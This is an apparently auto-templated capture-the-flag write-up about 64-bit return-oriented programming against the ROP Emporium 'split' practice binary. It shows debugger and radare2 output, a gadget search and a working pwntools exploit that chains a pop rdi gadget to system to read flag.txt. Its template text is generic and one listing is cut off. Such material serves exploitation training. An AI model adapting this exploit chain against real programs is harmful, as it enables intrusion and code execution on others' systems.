# Return Oriented Programming

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CAD67A279FB0E779`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-64bit-basic.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-64bit-basic.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for Return Oriented Programming.

## Concept

Public ctf collection write-up for Return Oriented Programming.

## Objective

Reproduce the documented solution for Return Oriented Programming and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, file, radare2, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** robin@oracle:~/ROP-Emporium$ gdb-gef -q split
Reading symbols from split...(no debugging symbols found)...done.
GEF for linux ready, type `gef' to start, `gef config' to configure
79 commands loaded for GDB 8.1.0.20180409-git using Python engine 3.6
[*] 1 command could not be loaded, run `gef missing` to know why.
gef➤  checksec
[+] checksec for '/home/robin/ROP-Emporium/split'
Canary                        : No
NX                            : Yes
PIE                           : No
Fortify                       : No
RelRO                         : Partial
gef➤

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** robin@oracle:~/ROP-Emporium$ r2 -AAAA split
[x] Analyze all flags starting with sym. and entry0 (aa)
[x] Analyze len bytes of instructions for references (aar)
[x] Analyze function calls (aac)
[x] Emulate code to find computed references (aae)
[x] Analyze consecutive function (aat)
[x] Constructing a function name for fcn.* and sym.func.* functions (aan)
[x] Type matching analysis for all functions (afta)
[0x00400650]> afl
0x00400000    2 64           fcn.rip
0x00400041    1 7            fcn.00400041
0x00400048    1 164          fcn.00400048
0x004005a0    3 26           sym._init
0x004005d0    1 6            sym.imp.puts
0x004005e0    1 6            sym.imp.system
0x004005f0    1 6            sym.imp.printf
0x00400600    1 6            sym.imp.memset
0x00400610    1 6            sym.imp.__libc_start_main
0x00400620    1 6            sym.imp.fgets
0x00400630    1 6            sym.imp.setvbuf
0x00400640    1 6            sub.__gmon_start___248_640
0x00400650    1 41           entry0
0x00400680    4 50   -> 41   sym.deregister_tm_clones
0x004006c0    3 53           sym.register_tm_clones
0x00400700    3 28           sym.__do_global_dtors_aux
0x00400720    4 38   -> 35   entry1.init
0x

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** robin@oracle:~/ROP-Emporium$ gdb-gef -q split
Reading symbols from split...(no debugging symbols found)...done.
GEF for linux ready, type `gef' to start, `gef config' to configure
79 commands loaded for GDB 8.1.0.20180409-git using Python engine 3.6
[*] 1 command could not be loaded, run `gef missing` to know why.
gef➤  pattern create 100
[+] Generating a pattern of 100 bytes
aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaa
[+] Saved as '$_gef0'
gef➤  r
Starting program: /home/robin/ROP-Emporium/split 
split by ROP Emporium
64bits

Contriving a reason to ask user for data...
> aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaa

Program received signal SIGSEGV, Segmentation fault.

-- snip --

──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────── threads ────
[#0] Id 1, Name: "split", stopped, reason: SIGSEGV
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** robin@oracle:~/ROP-Emporium$ ropper --file split --search 'pop rdi'
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rdi

[INFO] File: split
0x0000000000400883: pop rdi; ret;

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from pwn import *

p = process("./split")

payload = "A"*40  # padding 
payload += p64(0x400883) # pop_rdi
payload += p64(0x601060) # /bin/cat flag.txt
payload += p64(0x400810) # system

p.recvuntil(">") # This will recieve wait we reach this
p.sendline(payload) # Sending the payload afterwards as input
p.interactive()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** robin@oracle:~/ROP-Emporium$ echo "We got it" > flag.txt
robin@oracle:~/ROP-Emporium$ python split_exploit.py 
[+] Starting local process './split': pid 12495
[*] Switching to interactive mode
 We got it
[*] Got EOF while reading in interactive
$ 
[*] Process './split' stopped with exit code -11 (SIGSEGV) (pid 12495)
[*] Got EOF while sending in interactive
robin@oracle:~/ROP-Emporium$

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-64bit-basic.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-64bit-basic.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
